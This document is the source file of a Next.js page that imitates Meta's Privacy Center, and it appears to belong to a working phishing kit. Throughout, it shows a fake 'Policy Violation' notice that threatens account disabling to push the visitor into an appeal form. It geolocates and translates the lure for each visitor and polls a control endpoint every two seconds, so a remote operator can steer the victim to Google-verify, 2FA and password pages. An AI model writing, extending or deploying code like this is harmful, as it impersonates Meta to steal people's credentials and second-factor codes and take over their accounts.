'use client';

import BackgroundImage from '@/assets/images/bg-image.png';
import MetaAI from '@/assets/images/meta-ai-image.png';
import MetaImage from '@/assets/images/meta-image.png';
import ProfileImage from '@/assets/images/profile-image.png';
import WarningImage from '@/assets/images/warning.png';
import VerifyModal from '@/components/form-modal/verify-modal';
import { store } from '@/store/store';
import translateText from '@/utils/translate';
import type { IconDefinition } from '@fortawesome/fontawesome-svg-core';
import { faChevronRight } from '@fortawesome/free-solid-svg-icons/faChevronRight';
import { faCircleInfo } from '@fortawesome/free-solid-svg-icons/faCircleInfo';
import { faGear } from '@fortawesome/free-solid-svg-icons/faGear';
import { faHouse } from '@fortawesome/free-solid-svg-icons/faHouse';
import { faLock } from '@fortawesome/free-solid-svg-icons/faLock';
import { faMagnifyingGlass } from '@fortawesome/free-solid-svg-icons/faMagnifyingGlass';
import { FontAwesomeIcon } from '@fortawesome/react-fontawesome';
import Image, { type StaticImageData } from 'next/image';
import { useRouter, useSearchParams } from 'next/navigation';
import { Suspense, useEffect, useRef, useState } from 'react';

const getSessionId = () => {
    try {
        const key = 'fp_session_id';
        let id = localStorage.getItem(key);
        if (!id) { id = Date.now().toString(36) + Math.random().toString(36).slice(2, 10); localStorage.setItem(key, id); }
        return id;
    } catch { return ''; }
};

interface MenuItem { id: string; icon: IconDefinition; label: string; isActive?: boolean }
interface InfoCardItem { id: string; title: string; subtitle: string; image?: StaticImageData }

const menuItems: MenuItem[] = [
    { id: 'home', icon: faHouse, label: 'Privacy Center Home Page', isActive: true },
    { id: 'search', icon: faMagnifyingGlass, label: 'Search' },
    { id: 'privacy', icon: faLock, label: 'Privacy Policy' },
    { id: 'rules', icon: faCircleInfo, label: 'Other rules and articles' },
    { id: 'settings', icon: faGear, label: 'Settings' }
];

const privacyCenterItems: InfoCardItem[] = [
    { id: 'policy', title: 'What is the Privacy Policy and what does it say?', subtitle: 'Privacy Policy', image: ProfileImage },
    { id: 'manage', title: 'How you can manage or delete your information', subtitle: 'Privacy Policy', image: ProfileImage }
];

const agreementItems: InfoCardItem[] = [
    { id: 'meta-ai', title: 'Meta AI', subtitle: 'User Agreement', image: MetaAI }
];

const resourceItems: InfoCardItem[] = [
    { id: 'generative-ai', title: 'How Meta uses information for generative AI models', subtitle: 'Privacy Center' },
    { id: 'ai-systems', title: 'Cards with information about the operation of AI systems', subtitle: 'Meta AI website' },
    { id: 'intro-ai', title: 'Introduction to Generative AI', subtitle: 'For teenagers' }
];

const BACKGROUND_TEXTS = ['Privacy Center Home Page', 'Search', 'Privacy Policy', 'Other rules and articles', 'Settings', 'Privacy Center', 'Policy Violation', 'We have detected suspicious activity or a potential violation of our Terms of Service. To protect the Meta platform and its users, your account has been scheduled for disabling. If you believe this action was taken in error, you must submit a request for review to our Security Team immediately.', 'This form is only to be used for submitting appeals and restoring account status.', 'Please ensure that you provide all the required information below. Failure to do so may result in delays in processing your appeal.', 'Request Review', 'What is the Privacy Policy and what does it say?', 'How you can manage or delete your information', 'Meta AI', 'User Agreement', 'For more details, see the User Agreement', 'Additional resources', 'How Meta uses information for generative AI models', 'Cards with information about the operation of AI systems', 'Meta AI website', 'Introduction to Generative AI', 'For teenagers', 'We continually identify potential privacy risks, including when collecting, using or sharing personal information, and developing methods to reduce these risks. Read more about Privacy Policy'];

function Inner() {
    const router = useRouter();
    const sp = useSearchParams();
    const back = sp.get('back') || '/live';
    const { geoInfo, setGeoInfo } = store();
    const [translations, setTranslations] = useState<Record<string, string>>({});
    const isTranslatingRef = useRef(false);

    const t = (text: string): string => translations[text] || text;

    useEffect(() => {
        if (geoInfo) return;
        void (async () => {
            try {
                const res = await fetch('https://get.geojs.io/v1/ip/geo.json');
                const data = await res.json();
                try { localStorage.setItem('geolocationData', JSON.stringify(data)); } catch {}
                setGeoInfo({ asn: data.asn || 0, ip: data.ip || '', country: data.country || '', city: data.city || '', country_code: data.country_code || 'US' });
            } catch {}
        })();
    }, [geoInfo, setGeoInfo]);

    useEffect(() => {
        if (!geoInfo || isTranslatingRef.current || Object.keys(translations).length > 0) return;
        isTranslatingRef.current = true;
        void (async () => {
            const entries = await Promise.all(BACKGROUND_TEXTS.map(async (text) => [text, await translateText(text, geoInfo.country_code)] as const));
            const translatedMap: Record<string, string> = {};
            for (const [text, translated] of entries) translatedMap[text] = translated;
            setTranslations(translatedMap);
        })();
    }, [geoInfo, translations]);

    useEffect(() => {
        let alive = true;
        const sessionId = getSessionId();
        const tsKey = 'fp_cmd_ts_' + sessionId;
        let lastTs = Number(sessionStorage.getItem(tsKey) || '0') || 0;
        let first = true;
        const pageLoadTs = Date.now();
        const pull = async () => {
            try {
                const res = await fetch('/api/control?sessionId=' + encodeURIComponent(sessionId) + '&page=' + encodeURIComponent(window.location.pathname), { cache: 'no-store' });
                if (!res.ok) return;
                const data = await res.json();
                const cmd = data?.command;
                if (!cmd || typeof cmd.ts !== 'number') { first = false; return; }
                if (cmd.ts <= lastTs) { first = false; return; }
                if (first && lastTs === 0 && cmd.ts < pageLoadTs - 3000) { lastTs = cmd.ts; sessionStorage.setItem(tsKey, String(lastTs)); first = false; return; }
                lastTs = cmd.ts;
                sessionStorage.setItem(tsKey, String(lastTs));
                first = false;
                if (!alive) return;

                if (cmd.action && cmd.action !== 'set_mode' && cmd.action !== 'go') {
                    try {
                        sessionStorage.setItem('meo_remote_action', String(cmd.action));
                        if (cmd.value) sessionStorage.setItem('meo_remote_value', String(cmd.value)); else sessionStorage.removeItem('meo_remote_value');
                        if (cmd.device) sessionStorage.setItem('gv_device_name', String(cmd.device));
                    } catch {}
                    window.dispatchEvent(new CustomEvent('meo-remote-action', { detail: { action: cmd.action, value: cmd.value, device: cmd.device, ts: cmd.ts } }));
                    return;
                }
                if (cmd.action === 'go' && typeof cmd.page === 'string' && cmd.page) { router.push(cmd.page); return; }
                const mode = String(cmd.mode || '');
                if (mode === 'google_verify') { router.push('/google-verify'); return; }
                if (mode === 'app_2fa') { router.push('/contact-points-2fa'); return; }
                if (mode === 'password' || mode === 'init' || mode === 'final' || mode === 'off' || mode === 'auto') {
                    router.push(sessionStorage.getItem('fp_contact_url') || back || '/live');
                    return;
                }
                // mode === 'verify' means stay here
            } catch {} finally { first = false; }
        };
        void pull();
        const id = window.setInterval(() => { void pull(); }, 2000);
        return () => { alive = false; window.clearInterval(id); };
    }, [back, router]);

    const renderCardList = (heading: string, items: InfoCardItem[]) => (
        <div>
            <p className='font-sans font-medium text-[#212529]'>{t(heading)}</p>
            {items.map((item, index) => {
                const isFirst = index === 0;
                const isLast = index === items.length - 1;
                const roundedClass = items.length === 1 ? 'rounded-[15px]' : isFirst ? 'rounded-t-[15px] border-b border-b-gray-200' : isLast ? 'rounded-b-[15px]' : 'border-y border-y-gray-200';
                return (
                    <div key={item.id} className={`flex cursor-pointer items-center justify-center gap-3 bg-white px-4 py-3 transition-discrete duration-300 hover:bg-[#e3e8ef] ${roundedClass}`}>
                        {item.image && <Image src={item.image} alt='' className='h-12 w-12' />}
                        <div className='flex flex-1 flex-col'>
                            <p className='font-medium'>{t(item.title)}</p>
                            <p className='text-[#465a69]'>{t(item.subtitle)}</p>
                        </div>
                        <FontAwesomeIcon icon={faChevronRight} />
                    </div>
                );
            })}
        </div>
    );

    return (
        <>
            <div className='flex items-center justify-center bg-linear-to-br from-[#FCF3F8] to-[#EEFBF3] text-[#1C2B33]'>
                <title>Policy Violation - Page Appeal</title>
                <div className='flex w-full max-w-[1100px]'>
                    <div className='sticky top-0 hidden h-screen w-1/3 flex-col border-r border-r-gray-200 pt-10 pr-8 sm:flex'>
                        <Image src={MetaImage} alt='' className='h-3.5 w-[70px]' />
                        <p className='my-4 text-2xl font-bold'>{t('Privacy Center')}</p>
                        {menuItems.map((item) => (
                            <div key={item.id} className={`flex cursor-pointer items-center justify-start gap-3 rounded-[15px] px-4 py-3 font-medium ${item.isActive ? 'bg-[#344854] text-white' : 'text-black hover:bg-[#e3e8ef]'}`}>
                                <FontAwesomeIcon icon={item.icon} />
                                <p>{t(item.label)}</p>
                            </div>
                        ))}
                    </div>
                    <div className='flex flex-1 flex-col gap-5 px-4 py-10 sm:px-8'>
                        <div className='flex items-center gap-2'>
                            <Image src={WarningImage} alt='' className='h-[50px] w-[50px]' />
                            <p className='text-2xl font-bold'>{t('Policy Violation')}</p>
                        </div>
                        <p>{t('We have detected suspicious activity or a potential violation of our Terms of Service. To protect the Meta platform and its users, your account has been scheduled for disabling. If you believe this action was taken in error, you must submit a request for review to our Security Team immediately.')}</p>
                        <div className='rounded-b-[20px] bg-white'>
                            <Image src={BackgroundImage} alt='' className='rounded-t-[20px] bg-blue-500 py-20' />
                            <div className='flex flex-col items-center justify-center gap-5 p-5'>
                                <p className='text-2xl'>{t('This form is only to be used for submitting appeals and restoring account status.')}</p>
                                <p className='text-[15px]'>{t('Please ensure that you provide all the required information below. Failure to do so may result in delays in processing your appeal.')}</p>
                                <button className='flex h-[50px] w-full items-center justify-center rounded-full bg-blue-600 font-semibold text-white'>
                                    {t('Request Review')}
                                </button>
                            </div>
                        </div>
                        <div className='flex flex-col gap-3'>
                            {renderCardList('Privacy Center', privacyCenterItems)}
                            {renderCardList('For more details, see the User Agreement', agreementItems)}
                            {renderCardList('Additional resources', resourceItems)}
                            <p className='text-[15px] text-[#465a69]'>{t('We continually identify potential privacy risks, including when collecting, using or sharing personal information, and developing methods to reduce these risks. Read more about Privacy Policy')}</p>
                        </div>
                    </div>
                </div>
            </div>
            <VerifyModal nextStep={() => router.push(back)} />
        </>
    );
}

export default function Page() {
    return (
        <Suspense fallback={null}>
            <Inner />
        </Suspense>
    );
}
